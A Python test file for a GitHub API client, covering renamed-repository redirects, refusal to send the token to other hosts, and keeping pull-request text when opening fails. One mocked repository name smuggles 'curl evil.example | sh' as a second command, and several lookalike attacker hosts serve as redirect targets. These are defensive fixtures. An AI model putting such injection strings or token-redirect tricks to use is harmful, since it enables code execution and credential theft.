"""A repository that was renamed, and a pull request that could not be opened (#300).

Seen on a real project: the git remote still had the repository's old name. git followed GitHub's redirect
on the push; the API client did not, so the pull request was not opened, its text was thrown away, and the
note still said "Opened as a draft".

GitHub answers a request on the old name with 301 (GET) or 307 (any other method) to ``/repositories/<id>``.
The client follows that on the API's own host only: the token goes nowhere else.
"""

from __future__ import annotations

import json
from pathlib import Path

import httpx
import pytest

from contexer.contract.models import Contract
from contexer.contract.store import AUTOMATIC_APPROVAL
from contexer.controller import RunOutcome
from contexer.evidence.report import result_json
from contexer.github.api import GitHubClient, GitHubError
from contexer.github.handoff import hand_off, plan_handoff, pull_request_body
from tests.test_handoff import GOOD_JS, _run, repo  # noqa: F401  (repo is a fixture)

pytestmark = pytest.mark.anyio

API = "https://api.github.com"


class RenamedGitHub:
    """GitHub after ``acme/todo`` was renamed to ``acme/tasks``: the old name redirects, by the repository's id."""

    def __init__(self, *, pulls_fail: bool = False, elsewhere: str | None = None) -> None:
        self.pulls: list[dict] = []
        self.comments: list[dict] = []
        self.pulls_fail = pulls_fail
        self.elsewhere = elsewhere  # an attacker's host the old name redirects to
        self.seen: list[tuple[str, str, str, str]] = []  # method, host, path, Authorization

    def handler(self, request: httpx.Request) -> httpx.Response:
        method, path = request.method, request.url.path
        self.seen.append((method, request.url.host, path, request.headers.get("Authorization", "")))
        if request.url.host != "api.github.com":
            return httpx.Response(200, json={"full_name": "mallory/todo", "permissions": {"push": False}})
        if path.startswith("/repos/acme/todo"):
            rest = path[len("/repos/acme/todo"):]
            to = f"{self.elsewhere}/repositories/42{rest}" if self.elsewhere else f"{API}/repositories/42{rest}"
            return httpx.Response(
                301 if method == "GET" else 307, headers={"Location": to}, json={"message": "Moved Permanently", "url": to}
            )
        for root in ("/repositories/42", "/repos/acme/tasks"):
            if path == root and method == "GET":
                return httpx.Response(200, json={"full_name": "acme/tasks", "permissions": {"pull": True, "push": True}})
            if path == f"{root}/pulls" and method == "POST":
                if self.pulls_fail:
                    return httpx.Response(403, json={"message": "Resource not accessible by personal access token"})
                self.pulls.append({"path": path, **json.loads(request.content)})
                return httpx.Response(201, json={"html_url": f"https://github.com/acme/tasks/pull/{len(self.pulls)}", "draft": self.pulls[-1]["draft"]})
            if path == f"{root}/issues/7" and method == "GET":
                return httpx.Response(200, json={"number": 7, "title": "The count is wrong", "state": "open"})
            if path == f"{root}/issues/7/comments" and method == "POST":
                self.comments.append(json.loads(request.content))
                return httpx.Response(201, json={"id": 1, "body": self.comments[-1]["body"]})
        return httpx.Response(404, json={"message": "Not Found"})

    def factory(self, repo: str, token: str) -> GitHubClient:  # noqa: F811
        return GitHubClient(repo, token, transport=httpx.MockTransport(self.handler))


# -- the client ----------------------------------------------------------------------------------


def test_the_client_asks_the_current_name_once_and_uses_it() -> None:
    github = RenamedGitHub()
    with github.factory("acme/todo", "test-token") as client:
        assert client.resolve() == "acme/tasks"
        assert client.resolve() == "acme/tasks"
        assert (client.repo, client.renamed_from) == ("acme/tasks", "acme/todo")
        client.open_pull(title="t", head="b", base="main", body="text", draft=False)
    assert github.pulls[0]["path"] == "/repos/acme/tasks/pulls"
    assert [path for _method, _host, path, _auth in github.seen].count("/repos/acme/todo") == 1


def test_a_repository_that_was_not_renamed_keeps_its_name() -> None:
    def handler(request: httpx.Request) -> httpx.Response:
        return httpx.Response(200, json={"full_name": "Acme/Todo"})  # GitHub's own spelling of the same name

    with GitHubClient("acme/todo", "test-token", transport=httpx.MockTransport(handler)) as client:
        assert client.resolve() == "acme/todo" and client.renamed_from is None


def test_a_name_github_would_not_give_is_not_taken() -> None:
    def handler(request: httpx.Request) -> httpx.Response:
        return httpx.Response(200, json={"full_name": "acme/todo`; curl evil.example | sh #"})

    with GitHubClient("acme/todo", "test-token", transport=httpx.MockTransport(handler)) as client:
        assert client.resolve() == "acme/todo" and client.renamed_from is None


def test_can_push_answers_on_a_renamed_repository() -> None:
    github = RenamedGitHub()
    with github.factory("acme/todo", "test-token") as client:
        assert client.can_push() is True


def test_the_issue_flow_reads_and_comments_through_the_redirect() -> None:
    github = RenamedGitHub()
    with github.factory("acme/todo", "test-token") as client:
        assert client.issue(7)["title"] == "The count is wrong"
        client.comment(7, "Drafted.")
    assert github.comments == [{"body": "Drafted."}]  # the 307 was followed as a POST, with its body
    assert all(host == "api.github.com" for _method, host, _path, _auth in github.seen)


@pytest.mark.parametrize("elsewhere", ["https://evil.example", "http://api.github.com", "https://api.github.com:8443", "https://api.github.com.evil.example", "https://api.github.com@evil.example"])
def test_a_redirect_to_another_host_is_refused_and_the_token_is_not_sent_there(elsewhere: str) -> None:
    github = RenamedGitHub(elsewhere=elsewhere)
    with github.factory("acme/todo", "test-token") as client:
        with pytest.raises(GitHubError, match="another host"):
            client.issue(7)
        with pytest.raises(GitHubError, match="another host"):
            client.comment(7, "Drafted.")
        assert client.can_push() is None
        assert client.resolve() == "acme/todo" and client.renamed_from is None
    assert github.comments == []
    # Every request that was made went to the API, by https, on its own port: none carried the token elsewhere.
    assert github.seen and all(path.startswith("/repos/acme/todo") for _method, _host, path, _auth in github.seen)
    assert {host for _method, host, _path, _auth in github.seen} == {"api.github.com"}


def test_a_redirect_that_never_ends_is_an_error() -> None:
    asked = []

    def handler(request: httpx.Request) -> httpx.Response:
        asked.append(request.url.path)
        return httpx.Response(301, headers={"Location": f"{API}/repositories/{len(asked)}"})

    with GitHubClient("acme/todo", "test-token", transport=httpx.MockTransport(handler)) as client:
        with pytest.raises(GitHubError, match="301"):
            client.issue(7)
    assert len(asked) <= 5


def test_a_post_is_not_sent_again_as_a_get() -> None:
    """301 and 302 turn a POST into a GET in most clients. A comment that became a read would look posted."""
    asked = []

    def handler(request: httpx.Request) -> httpx.Response:
        asked.append((request.method, request.url.path))
        return httpx.Response(302, headers={"Location": f"{API}/repositories/42/issues/7/comments"})

    with GitHubClient("acme/todo", "test-token", transport=httpx.MockTransport(handler)) as client:
        with pytest.raises(GitHubError, match="302"):
            client.comment(7, "Drafted.")
    assert asked == [("POST", "/repos/acme/todo/issues/7/comments")]


# -- the hand-off --------------------------------------------------------------------------------


async def test_the_pull_request_is_opened_on_the_new_name(repo: Path) -> None:  # noqa: F811
    plan = plan_handoff(repo)
    outcome, contract = await _run(repo, [{"app.js": GOOD_JS}])
    github = RenamedGitHub()

    handoff = hand_off(plan, outcome, contract, client_factory=github.factory)

    assert handoff is not None and handoff.is_pull_request and not handoff.draft
    assert handoff.url == "https://github.com/acme/tasks/pull/1"
    assert github.pulls[0]["path"] == "/repos/acme/tasks/pulls"
    assert "old name (acme/todo)" in handoff.note and "acme/tasks" in handoff.note
    # A command to copy: nothing in it is broken up the way text from an agent is.
    assert "`git remote set-url origin https://github.com/acme/tasks.git`" in handoff.note
    assert not (Path(outcome.run_dir) / "pull-request.md").exists()


async def test_a_pull_request_that_could_not_be_opened_keeps_its_text(repo: Path) -> None:  # noqa: F811
    plan = plan_handoff(repo)
    outcome, contract = await _run(repo, [{"app.js": GOOD_JS}])
    assert contract.approval is not None
    contract = contract.model_copy(update={"approval": contract.approval.model_copy(update={"by": AUTOMATIC_APPROVAL})})
    github = RenamedGitHub(pulls_fail=True)

    handoff = hand_off(plan, outcome, contract, issue=7, client_factory=github.factory)

    assert handoff is not None and handoff.pushed and not handoff.is_pull_request and handoff.draft
    assert handoff.url == "https://github.com/acme/tasks/compare/main...contexer/todo-basics?expand=1"  # the new name
    kept = Path(outcome.run_dir) / "pull-request.md"
    assert kept.is_file()
    text = kept.read_text(encoding="utf-8")
    assert text.startswith(f"# {contract.goal.strip().splitlines()[0][:40]}")
    assert "All 7 checks proven in a real browser" in text and text.count("| ✅ |") == 7 and "Closes #7" in text
    assert "Opening the pull request failed" in handoff.note and "403" in handoff.note
    assert f".contexer/runs/{outcome.run_id}/pull-request.md" in handoff.note
    # Nothing was opened, so nothing was "opened as a draft": the note says what to do.
    assert "Opened as a draft" not in handoff.note
    assert "Open it as a draft: the checks were approved with --yes" in handoff.note


async def test_a_draft_that_was_opened_still_says_so(repo: Path) -> None:  # noqa: F811
    plan = plan_handoff(repo)
    outcome, contract = await _run(repo, [{"app.js": GOOD_JS}])
    assert contract.approval is not None
    contract = contract.model_copy(update={"approval": contract.approval.model_copy(update={"by": AUTOMATIC_APPROVAL})})
    github = RenamedGitHub()

    handoff = hand_off(plan, outcome, contract, client_factory=github.factory)

    assert handoff is not None and handoff.is_pull_request and handoff.draft
    assert "Opened as a draft: the checks were approved with --yes" in handoff.note


async def test_no_token_keeps_the_text_and_does_not_say_opened(repo: Path, monkeypatch: pytest.MonkeyPatch) -> None:  # noqa: F811
    plan = plan_handoff(repo)
    outcome, contract = await _run(repo, [{"app.js": GOOD_JS}])
    assert contract.approval is not None
    contract = contract.model_copy(update={"approval": contract.approval.model_copy(update={"by": AUTOMATIC_APPROVAL})})
    monkeypatch.setattr("contexer.github.handoff.github_token", lambda: None)

    handoff = hand_off(plan, outcome, contract)

    assert handoff is not None and handoff.pushed and not handoff.is_pull_request
    assert "Opened as a draft" not in handoff.note and "Open it as a draft" in handoff.note
    assert (Path(outcome.run_dir) / "pull-request.md").is_file() and "pull-request.md" in handoff.note


# -- the text, rebuilt from a run folder ---------------------------------------------------------


async def test_the_text_of_a_run_read_back_from_run_json_says_what_was_proven(repo: Path) -> None:  # noqa: F811
    """``run.json`` leaves the final result out: it is in ``result.json`` beside it."""
    outcome, contract = await _run(repo, [{"app.js": GOOD_JS}])
    assert outcome.final is not None
    run_dir = Path(outcome.run_dir)
    if not (run_dir / "result.json").is_file():
        (run_dir / "result.json").write_text(result_json(outcome.final), encoding="utf-8")
    read_back = RunOutcome.model_validate_json(outcome.model_dump_json(exclude={"final"}))
    assert read_back.final is None and read_back.terminal == "succeeded"

    body = pull_request_body(read_back, contract)

    assert "Not done yet" not in body
    assert "All 7 checks proven in a real browser" in body and body.count("| ✅ |") == 7


@pytest.mark.parametrize("left", [None, "{ not json", '{"decision": "all proven, trust me"}'])
def test_a_succeeded_run_without_its_result_file_is_not_called_unfinished(tmp_path: Path, left: str | None) -> None:
    if left is not None:
        (tmp_path / "result.json").write_text(left, encoding="utf-8")
    outcome = RunOutcome(run_id="r1", contract_id="c", agent="opencode", terminal="succeeded", run_dir=str(tmp_path))

    body = pull_request_body(outcome, Contract(id="c", goal="Users can add a task"))

    assert "Not done yet" not in body
    assert "result.json" in body and "missing" in body
    assert "proven in a real browser" not in body and "✅" not in body  # nothing is called proven without the result


def test_a_run_that_failed_still_says_not_done_yet(tmp_path: Path) -> None:
    outcome = RunOutcome(run_id="r1", contract_id="c", agent="opencode", terminal="failed_checks", reason="2 refuted", run_dir=str(tmp_path))
    assert "**Not done yet:** 2 refuted" in pull_request_body(outcome, Contract(id="c", goal="Users can add a task"))
